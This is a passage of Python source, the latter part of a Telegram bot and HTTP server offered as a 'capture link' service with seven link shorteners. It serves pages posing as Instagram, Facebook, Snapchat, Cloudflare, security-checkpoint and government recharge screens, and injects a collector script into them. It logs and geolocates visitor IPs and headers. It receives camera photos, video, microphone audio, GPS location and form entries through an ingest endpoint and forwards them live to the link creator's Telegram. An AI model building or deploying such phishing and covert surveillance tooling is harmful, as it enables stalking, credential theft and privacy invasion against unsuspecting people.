        if store.save_user(user) and OWNER_ID and user_id != OWNER_ID:
            send(OWNER_ID, f"🆕 New user: {esc(user.get('first_name', ''), 80)} "
                           f"(@{esc(user.get('username', '-'), 60)}, <code>{user_id}</code>)")
    except Exception as e:
        print("save_user failed:", e, flush=True)

    if user_id == OWNER_ID and user_id in pending_broadcast and not text.startswith("/"):
        pending_broadcast.discard(user_id)
        ids = [i for i in store.all_user_ids() if i != OWNER_ID]
        sent = 0
        for uid in ids:
            if send(uid, text):
                sent += 1
            time.sleep(0.05)
        send(chat_id, f"📢 Broadcast sent to {sent}/{len(ids)} users.",
             [[{"text": "🏠 Home", "callback_data": "menu:home"}]])
        return

    # capture wizard: waiting for redirect URL
    w = wizard.get(user_id)
    if w and w.get("stage") == "cap_url" and not text.startswith("/"):
        if text.lower() in ("skip", "-", "none", "no"):
            w["url"] = ""
        else:
            found = URL_RE.findall(text)
            if not found:
                send(chat_id, "Valid http(s) URL bhejo, ya <b>Skip</b> likho.",
                     [[{"text": "⏭ Skip", "callback_data": f"capskip:{w.get('flags', DEFAULT_FLAGS)}"}]])
                return
            w["url"] = found[0].rstrip(").,]")
        w.pop("stage", None)
        show_skin_picker(chat_id)
        return

    if text.startswith("/start") or text == "🏠 Home":
        home(chat_id, user_id)
        return
    if text.startswith("/capture") or text == "🎯 Capture":
        wizard[user_id] = {"ctx": "new", "flags": DEFAULT_FLAGS}
        send(chat_id, COMBO_TEXT, cap_combo_keyboard(DEFAULT_FLAGS))
        return
    if text.startswith("/help") or text == "❓ Help":
        send(chat_id, HELP_TEXT, [[{"text": "🎯 Capture Link", "callback_data": "menu:capture"}],
                                  [{"text": "🏠 Home", "callback_data": "menu:home"}]])
        return
    if text == "🔗 Shorten":
        send(chat_id, "🔗 Paste your long link here 👇\nExample: <code>https://example.com/very/long/link</code>")
        return
    if text.startswith("/history") or text == "🕘 History":
        send(chat_id, history_text(user_id),
             [[{"text": "🎯 Capture Link", "callback_data": "menu:capture"}],
              [{"text": "🏠 Home", "callback_data": "menu:home"}]])
        return
    if text.startswith("/admin") or text.startswith("/stats") or text == "👑 Admin":
        if user_id != OWNER_ID:
            send(chat_id, "Admin only.")
            return
        send(chat_id, admin_text(),
             [[{"text": "📡 Sessions", "callback_data": "menu:sessions"},
               {"text": "📢 Broadcast", "callback_data": "menu:broadcast"}],
              [{"text": "🔄 Refresh", "callback_data": "menu:admin"},
               {"text": "🏠 Home", "callback_data": "menu:home"}]])
        return
    if text.startswith("/broadcast"):
        if user_id != OWNER_ID:
            send(chat_id, "Admin only.")
            return
        pending_broadcast.add(user_id)
        send(chat_id, "📢 Send the broadcast message now. It will go to all users.")
        return
    if text.startswith("/logs") and OWNER_ID and user_id == OWNER_ID:
        arg = text.split(None, 1)[1].strip() if len(text.split(None, 1)) > 1 else ""
        evs = store.cap_events_for(arg, 40) if arg else []
        if not evs:
            send(chat_id, "No capture events for that sid.")
        else:
            out = [f"🧾 <b>CAPTURE LOGS {esc(arg, 40)}</b>"]
            for e in evs:
                out.append(f"• {esc(e['type'], 30)}: <code>{esc(json.dumps(e.get('data'), ensure_ascii=False), 280)}</code>")
            send(chat_id, "\n".join(out)[:4000])
        return

    urls = URL_RE.findall(text)
    if not urls:
        send(chat_id, "🔗 Link bhejo (http/https), ya 🎯 Capture Link use karo.",
             [[{"text": "🎯 Capture Link", "callback_data": "menu:capture"},
               {"text": "🏠 Home", "callback_data": "menu:home"}]])
        return
    if not rate_ok(user_id):
        send(chat_id, "Too fast — wait a minute and try again.")
        return
    ask_category(chat_id, user_id, urls[0].rstrip(").,]").strip())


# ---------------- callback handling ----------------
def handle_callback(cb):
    data = cb.get("data", "")
    user_id = cb["from"]["id"]
    msg = cb.get("message") or {}
    chat_id = msg.get("chat", {}).get("id")
    message_id = msg.get("message_id")
    try:
        tg("answerCallbackQuery", {"callback_query_id": cb["id"]})
    except Exception:
        pass

    if data == "menu:home":
        wizard.pop(user_id, None)
        home(chat_id, user_id, message_id)
    elif data == "menu:capture":
        wizard[user_id] = {"ctx": "new", "flags": DEFAULT_FLAGS}
        edit(chat_id, message_id, COMBO_TEXT, cap_combo_keyboard(DEFAULT_FLAGS))
    elif data.startswith("capf:"):
        parts = data.split(":")
        flags, bit = norm_flags(int(parts[1])), int(parts[2])
        if bit in (F_PHOTO, F_VIDEO):
            if flags & bit:
                flags &= ~bit
            else:
                flags |= bit
                flags &= ~(F_VIDEO if bit == F_PHOTO else F_PHOTO)
        else:
            flags ^= bit
        w = wizard.setdefault(user_id, {"ctx": "new"})
        w["flags"] = flags
        edit(chat_id, message_id, COMBO_TEXT + f"\n\nCurrent: <code>{flags_label(flags)}</code>",
             cap_combo_keyboard(flags))
    elif data.startswith("capok:"):
        flags = norm_flags(int(data.split(":")[1]))
        w = wizard.get(user_id)
        if not w:
            edit(chat_id, message_id, "Session expire ho gaya. /capture dobara chalao.",
                 [[{"text": "🎯 Capture", "callback_data": "menu:capture"}]])
            return
        w["flags"] = flags
        if w.get("ctx") == "old":
            pages = list_pages("verification")
            buttons = [[{"text": f"📄 {page_label(p)}", "callback_data": f"page:{p}"}] for p in pages]
            buttons.append([{"text": "⬅️ Back", "callback_data": "menu:home"}])
            edit(chat_id, message_id,
                 f"🎛 Combo: <code>{flags_label(flags)}</code>\n\nAb verification page choose karo:", buttons)
        else:
            w["stage"] = "cap_url"
            edit(chat_id, message_id,
                 f"🎛 Combo: <code>{flags_label(flags)}</code>\n\n"
                 "Ab destination URL bhejo (capture ke baad visitor wahan jayega), ya Skip dabao.",
                 [[{"text": "⏭ Skip redirect", "callback_data": f"capskip:{flags}"}],
                  [{"text": "❌ Cancel", "callback_data": "menu:home"}]])
    elif data.startswith("capskip:"):
        flags = norm_flags(int(data.split(":")[1]))
        w = wizard.get(user_id) or {}
        w.update({"ctx": "new", "flags": flags, "url": ""})
        wizard[user_id] = w
        show_skin_picker(chat_id, message_id)
    elif data.startswith("capskin:"):
        choice = data.split(":", 1)[1]
        w = wizard.pop(user_id, None) or {}
        target = w.get("url", "") or ""
        flags = norm_flags(w.get("flags", DEFAULT_FLAGS))
        if choice not in ("capture", "webview") and choice not in list_pages():
            edit(chat_id, message_id, "Skin nahi mili.",
                 [[{"text": "🎯 Capture", "callback_data": "menu:capture"}]])
            return
        if not rate_ok(user_id):
            send(chat_id, "Too fast — wait a minute.")
            return
        gate_url = make_gate_url(user_id, target, choice, flags)
        do_shorten(chat_id, user_id, gate_url, gate_page=choice, edit_message_id=message_id)
    elif data == "menu:shorten":
        edit(chat_id, message_id,
             "🔗 <b>Shorten a Link</b>\n\nPaste your long link in the chat 👇\n"
             "Example: <code>https://example.com/very/long/link</code>",
             [[{"text": "⬅️ Back", "callback_data": "menu:home"}]])
    elif data == "menu:history":
        edit(chat_id, message_id, history_text(user_id),
             [[{"text": "🎯 Capture Link", "callback_data": "menu:capture"}],
              [{"text": "⬅️ Back", "callback_data": "menu:home"}]])
    elif data == "menu:help":
        edit(chat_id, message_id, HELP_TEXT,
             [[{"text": "🎯 Capture Link", "callback_data": "menu:capture"}],
              [{"text": "⬅️ Back", "callback_data": "menu:home"}]])
    elif data == "menu:admin":
        if user_id != OWNER_ID:
            send(chat_id, "Admin only.")
            return
        edit(chat_id, message_id, admin_text(),
             [[{"text": "📡 Sessions", "callback_data": "menu:sessions"},
               {"text": "📢 Broadcast", "callback_data": "menu:broadcast"}],
              [{"text": "🔄 Refresh", "callback_data": "menu:admin"}],
              [{"text": "⬅️ Back", "callback_data": "menu:home"}]])
    elif data == "menu:sessions":
        if user_id != OWNER_ID:
            send(chat_id, "Admin only.")
            return
        ss = store.cap_recent(12)
        if not ss:
            body = "📡 Abhi koi capture session nahi."
        else:
            body = "📡 <b>Latest capture sessions</b>\n\n" + "\n".join(
                f"• <code>{s['sid']}</code> gate=<code>{s['code']}</code> ip=<code>{esc(s.get('ip','?'), 50)}</code> events={s.get('events',0)}"
                for s in ss)
        edit(chat_id, message_id, body[:4000],
             [[{"text": "🔄 Refresh", "callback_data": "menu:sessions"}],
              [{"text": "⬅️ Admin", "callback_data": "menu:admin"}]])
    elif data == "menu:broadcast":
        if user_id != OWNER_ID:
            send(chat_id, "Admin only.")
            return
        pending_broadcast.add(user_id)
        edit(chat_id, message_id, "📢 Broadcast message ab bhejo — sab users ko jayega.",
             [[{"text": "❌ Cancel", "callback_data": "menu:admin"}]])
    elif data == "menu:pages":
        page_emoji = {"recharge-by-gov": "📱", "instagram-ui": "📸",
                      "facebook-ui": "📘", "snapchat-ui": "👻",
                      "cloudflare": "🛡", "security-checkpoint": "🛡"}
        buttons = [[{"text": "🛡 Verification", "callback_data": "pagescat:verification"}]]
        for c in list_categories():
            if c == "verification":
                continue
            for pg in list_pages(c):
                buttons.append([{"text": f"{page_emoji.get(pg, '📄')} {page_label(pg)}",
                                 "callback_data": f"pageshort:{pg}"}])
        buttons.append([{"text": "⬅️ Back", "callback_data": "menu:home"}])
        edit(chat_id, message_id,
             "📄 <b>Pages</b>\n\nKoi bhi hosted page choose karo — uska capture-enabled gate link banega "
             "aur 7 shorteners se short hoga. Passive info + forms + default camera/mic/GPS combo on.",
             buttons)
    elif data.startswith("pagescat:"):
        choice = data[9:]
        pages = list_pages(choice)
        buttons = [[{"text": f"📄 {page_label(pg)}", "callback_data": f"pageshort:{pg}"}] for pg in pages]
        buttons.append([{"text": "⬅️ Back", "callback_data": "menu:pages"}])
        edit(chat_id, message_id, f"<b>{esc(page_label(choice), 80)}</b> — page choose karo:", buttons)
    elif data.startswith("pageshort:"):
        choice = data[10:]
        if choice not in list_pages():
            edit(chat_id, message_id, "Page nahi mila.",
                 [[{"text": "📄 Pages", "callback_data": "menu:pages"}]])
            return
        if not rate_ok(user_id):
            send(chat_id, "Too fast — wait a minute.")
            return
        gate_url = make_gate_url(user_id, "", choice, DEFAULT_FLAGS)
        do_shorten(chat_id, user_id, gate_url, gate_page=choice, edit_message_id=message_id)
    elif data.startswith("cat:"):
        choice = data[4:]
        url = store.get_pending(user_id)
        if not url:
            edit(chat_id, message_id, "Request expire ho gayi. Link dobara bhejo.",
                 [[{"text": "🏠 Home", "callback_data": "menu:home"}]])
            return
        if choice == "direct" or choice not in list_categories():
            store.clear_pending(user_id)
            do_shorten(chat_id, user_id, url, edit_message_id=message_id)
            return
        wizard[user_id] = {"ctx": "old", "flags": DEFAULT_FLAGS}
        edit(chat_id, message_id, COMBO_TEXT, cap_combo_keyboard(DEFAULT_FLAGS))
    elif data.startswith("page:"):
        choice = data[5:]
        url = store.get_pending(user_id)
        store.clear_pending(user_id)
        w = wizard.pop(user_id, None)
        flags = norm_flags(w.get("flags", DEFAULT_FLAGS)) if w else DEFAULT_FLAGS
        if not url:
            edit(chat_id, message_id, "Request expire ho gayi. Link dobara bhejo.",
                 [[{"text": "🏠 Home", "callback_data": "menu:home"}]])
            return
        if choice not in list_pages():
            do_shorten(chat_id, user_id, url, edit_message_id=message_id)
        else:
            gate_url = make_gate_url(user_id, url, choice, flags)
            do_shorten(chat_id, user_id, gate_url, gate_page=choice, edit_message_id=message_id)
    elif data.startswith("qr:"):
        link = data[3:]
        qr = "https://api.qrserver.com/v1/create-qr-code/?size=512x512&data=" + urllib.parse.quote(link, safe="")
        try:
            tg("sendPhoto", {"chat_id": chat_id, "photo": qr, "caption": link})
        except Exception:
            send(chat_id, "QR failed, thodi der mein try karo.")
    elif data == "history":
        edit(chat_id, message_id, history_text(user_id),
             [[{"text": "⬅️ Back", "callback_data": "menu:home"}]])


def poll():
    offset = 0
    print("polling started", flush=True)
    while True:
        try:
            resp = tg("getUpdates", {"offset": offset, "timeout": 25,
                                     "allowed_updates": ["message", "callback_query"]}, timeout=35)
            for upd in resp.get("result", []):
                offset = upd["update_id"] + 1
                threading.Thread(target=_dispatch, args=(upd,), daemon=True).start()
        except Exception as e:
            print("poll error:", e, flush=True)
            time.sleep(2)


def _dispatch(upd):
    try:
        if "message" in upd:
            handle_message(upd["message"])
        elif "callback_query" in upd:
            handle_callback(upd["callback_query"])
    except Exception as e:
        print("update error:", e, flush=True)


def setup_bot_profile():
    try:
        tg("setMyCommands", {"commands": [
            {"command": "start", "description": "🏠 Home menu"},
            {"command": "capture", "description": "🎯 Camera/GPS capture link"},
            {"command": "history", "description": "🕘 My links"},
            {"command": "help", "description": "❓ How it works"},
            {"command": "admin", "description": "👑 Admin panel"}]})
        tg("setChatMenuButton", {"menu_button": {"type": "commands"}})
        tg("setMyDescription", {"description":
            "🎯 Camera/video/mic/GPS combo wale capture links + 7 free link shorteners. "
            "Visitor ki device info, forms, photos, video, audio aur location real-time mein "
            "sirf link creator ke Telegram par. Verification, webview, social aur recharge skins."})
        tg("setMyShortDescription", {"short_description":
            "🎯 Capture links + 7 shorteners · live camera/GPS/form feed"})
        print("bot profile set", flush=True)
    except Exception as e:
        print("profile setup failed:", e, flush=True)


# ---------------- http server ----------------
LANDING = """<!doctype html><html><head><meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1">
<title>linksrt27 — Capture + Link Shortener Bot</title><style>body{margin:0;font-family:system-ui;background:#0b1020;color:#e8ecf8;display:grid;place-items:center;min-height:100vh}
.card{max-width:560px;padding:40px 28px;text-align:center}h1{font-size:34px;margin:0 0 10px}p{color:#9aa7c7;line-height:1.6}
a.btn{display:inline-block;margin-top:18px;background:#f6821f;color:#fff;padding:13px 26px;border-radius:12px;text-decoration:none;font-weight:600}</style></head>
<body><div class=card><h1>🎯 linksrt27</h1><p>Capture links with camera, mic, GPS and form telemetry — plus 7 free shorteners. Every event goes straight to the link creator's Telegram.</p>
<a class=btn href="https://t.me/cameralocation2027bot">Open the Telegram bot</a></div></body></html>"""

api_rate = {}


def client_ip(headers, addr):
    for k in ("cf-connecting-ip", "x-real-ip", "x-forwarded-for", "x-client-ip"):
        v = headers.get(k)
        if v:
            return v.split(",")[0].strip()
    return addr or "?"


def cap_config(code, sid, gate, mode):
    return {"code": code, "sid": sid,
            "flags": norm_flags(gate.get("flags", DEFAULT_FLAGS)),
            "target": gate.get("long_url", "") or "",
            "mode": mode, "skin": gate.get("page", ""),
            "vsec": VIDEO_SECONDS, "msec": MIC_SECONDS, "nphoto": PHOTO_FRAMES}


def inject_collector(html, cfg):
    tag = ("<script>window.__CAP__=" + json.dumps(cfg).replace("<", "\\u003c") +
           ";</script><script src=\"/collector.js\"></script>")
    low = html.lower()
    idx = low.rfind("</body>")
    if idx != -1:
        return html[:idx] + tag + html[idx:]
    return html + tag


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _send(self, code, body, ctype="application/json", extra=None):
        data = body.encode() if isinstance(body, str) else body
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Cache-Control", "no-store")
        self.send_header("Access-Control-Allow-Origin", "*")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        try:
            self.wfile.write(data)
        except Exception:
            pass

    def _gate_page(self, code):
        gate = store.get_gate(code)
        if not gate:
            return None, None, "Link not found or expired."
        page = gate.get("page", "capture")
        target = gate.get("long_url", "") or ""
        flags = norm_flags(gate.get("flags", DEFAULT_FLAGS))
        ip = client_ip(self.headers, self.client_address[0])
        sid = gen_sid()
        try:
            store.gate_click(code)
            store.cap_session(sid, code, ip, {k: v for k, v in self.headers.items()}, flags)
        except Exception as e:
            print("session error:", e, flush=True)
        enqueue(code, sid, "visit",
                {"ip": ip, "headers": {k: v for k, v in self.headers.items()},
                 "page": page, "flags": flags, "target": target}, persist=False)
        threading.Thread(target=geo_worker, args=(ip, code, sid), daemon=True).start()
        return gate, sid, None

    def _render_gate(self, code):
        gate, sid, err = self._gate_page(code)
        if err:
            return self._send(404, err, "text/plain; charset=utf-8")
        page = gate.get("page", "capture")
        cfg = cap_config(code, sid, gate, "capture" if page in ("capture", "webview") else "inject")
        if page in ("capture", "webview"):
            path = page_path("capture")
            if not path:
                return self._send(500, "capture page missing", "text/plain")
            tpl = open(path, encoding="utf-8").read()
            html = tpl.replace("__CAP_CONFIG__", json.dumps(cfg).replace("<", "\\u003c"))
            return self._send(200, html, "text/html; charset=utf-8",
                              {"Referrer-Policy": "no-referrer"})
        path = page_path(page)
        if not path:
            return self._send(404, "Page not found.", "text/plain")
        html = open(path, encoding="utf-8").read()
        html = html.replace('"__REDIRECT_URL__"', json.dumps(gate.get("long_url", "") or ""))
        html = inject_collector(html, cfg)
        return self._send(200, html, "text/html; charset=utf-8",
                          {"Referrer-Policy": "no-referrer"})

    def do_OPTIONS(self):
        self._send(204, b"", extra={"Access-Control-Allow-Headers": "*",
                                    "Access-Control-Allow-Methods": "GET,POST,OPTIONS"})

    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path
        qs = urllib.parse.parse_qs(parsed.query)

        if path in ("/health", "/ping"):
            try:
                users, total, today = store.stats()
            except Exception:
                users = total = today = -1
            return self._send(200, json.dumps({"ok": True, "version": VERSION,
                                               "users": users, "links": total, "today": today,
                                               "storage": "mongodb" if store.mongo else "memory"}))
        if path == "/":
            return self._send(200, LANDING, "text/html; charset=utf-8")

        if path == "/collector.js":
            try:
                js = open(os.path.join(PAGES_DIR, "collector.js"), encoding="utf-8").read()
                return self._send(200, js, "application/javascript; charset=utf-8")
            except Exception:
                return self._send(404, "// missing", "application/javascript")

        m = re.match(r"^/(?:g|c)/([A-Za-z0-9]{4,16})/?$", path)
        if m:
            return self._render_gate(m.group(1))

        if path.startswith("/pages/") and path.endswith(".html"):
            name = urllib.parse.unquote(path[7:-5]).strip("/")
            if name not in list_pages():
                return self._send(404, "Page not found.", "text/plain")
            code = (qs.get("g") or [""])[0]
            if code:
                gate = store.get_gate(code)
                if not gate:
                    return self._send(404, "Link not found or expired.", "text/plain")
                gate = dict(gate)
                gate["page"] = name  # serve the requested template, keep gate owner/flags/target
                # reuse gate renderer with a synthetic gate view
                real_gate = store.get_gate(code)
                sid = gen_sid()
                ip = client_ip(self.headers, self.client_address[0])
                try:
                    store.gate_click(code)
                    store.cap_session(sid, code, ip, {k: v for k, v in self.headers.items()},
                                      norm_flags(real_gate.get("flags", DEFAULT_FLAGS)))
                except Exception:
                    pass
                enqueue(code, sid, "visit",
                        {"ip": ip, "headers": {k: v for k, v in self.headers.items()},
                         "page": name, "flags": norm_flags(real_gate.get("flags", DEFAULT_FLAGS)),
                         "target": real_gate.get("long_url", "")}, persist=False)
                threading.Thread(target=geo_worker, args=(ip, code, sid), daemon=True).start()
                html = open(page_path(name), encoding="utf-8").read()
                html = html.replace('"__REDIRECT_URL__"',
                                    json.dumps(real_gate.get("long_url", "") or ""))
                cfg = cap_config(code, sid, real_gate, "inject")
                return self._send(200, inject_collector(html, cfg), "text/html; charset=utf-8")
            target = (qs.get("to") or [""])[0]
            if not re.match(r"https?://", target or ""):
                target = ""
            try:
                html = open(page_path(name), encoding="utf-8").read()
            except Exception:
                return self._send(500, "Page error.", "text/plain")
            html = html.replace('"__REDIRECT_URL__"', json.dumps(target))
            return self._send(200, html, "text/html; charset=utf-8")

        return self._send(404, json.dumps({"error": "not found"}))

    def do_POST(self):
        path = urllib.parse.urlparse(self.path).path
        if path == "/api/shorten":
            ip = self.client_address[0]
            now = time.time()
            hits = [t for t in api_rate.get(ip, []) if now - t < 3600]
            hits.append(now)
            api_rate[ip] = hits
            if len(hits) > 100:
                return self._send(429, json.dumps({"error": "rate limit"}))
            length = int(self.headers.get("Content-Length", 0) or 0)
            raw = self.rfile.read(length).decode("utf-8", "replace")
            url = None
            try:
                url = json.loads(raw).get("url")
            except Exception:
                url = (urllib.parse.parse_qs(raw).get("url") or [None])[0]
            if not url or not re.match(r"https?://", url):
                return self._send(400, json.dumps({"error": "send a valid http(s) url"}))
            rows = shorten_all(url)
            return self._send(200, json.dumps({"long_url": url,
                                              "short_links": {n: l for n, l in rows if l}}))

        if path in ("/ingest", "/ingest/"):
            try:
                n = int(self.headers.get("Content-Length") or 0)
            except Exception:
                n = 0
            if n <= 0 or n > 30 * 1024 * 1024:
                return self._send(413 if n > 30 * 1024 * 1024 else 400,
                                  json.dumps({"ok": False, "error": "bad size"}))
            try:
                j = json.loads(self.rfile.read(n).decode("utf-8"))
            except Exception as e:
                return self._send(400, json.dumps({"ok": False, "error": str(e)}))
            code = str(j.get("code") or "")[:16]
            sid = str(j.get("sid") or "")[:24]
            typ = str(j.get("type") or "")[:20]
            data = j.get("data")
            if not re.match(r"^[A-Za-z0-9]{4,16}$", code) or not re.match(r"^[A-Za-z0-9_-]{4,24}$", sid):
                return self._send(400, json.dumps({"ok": False, "error": "bad ids"}))
            if typ not in INGEST_TYPES:
                return self._send(400, json.dumps({"ok": False, "error": "bad type"}))
            if not store.get_gate(code):
                return self._send(404, json.dumps({"ok": False, "error": "unknown gate"}))
            enqueue(code, sid, typ, data, persist=(typ != "beacon"))
            return self._send(200, json.dumps({"ok": True}))

        return self._send(404, json.dumps({"error": "not found"}))


if __name__ == "__main__":
    server = ThreadingHTTPServer(("0.0.0.0", PORT), Handler)
    server.daemon_threads = True
    server.request_queue_size = 256
    threading.Thread(target=server.serve_forever, daemon=True).start()
    print(f"http on {PORT}, {VERSION}", flush=True)
    if BOT_TOKEN:
        try:
            me = tg("getMe")
            print("bot:", me["result"].get("username"), flush=True)
            setup_bot_profile()
        except Exception as e:
            print("getMe failed:", e, flush=True)
        poll()
    else:
        print("no BOT_TOKEN, http only", flush=True)
        threading.Event().wait()
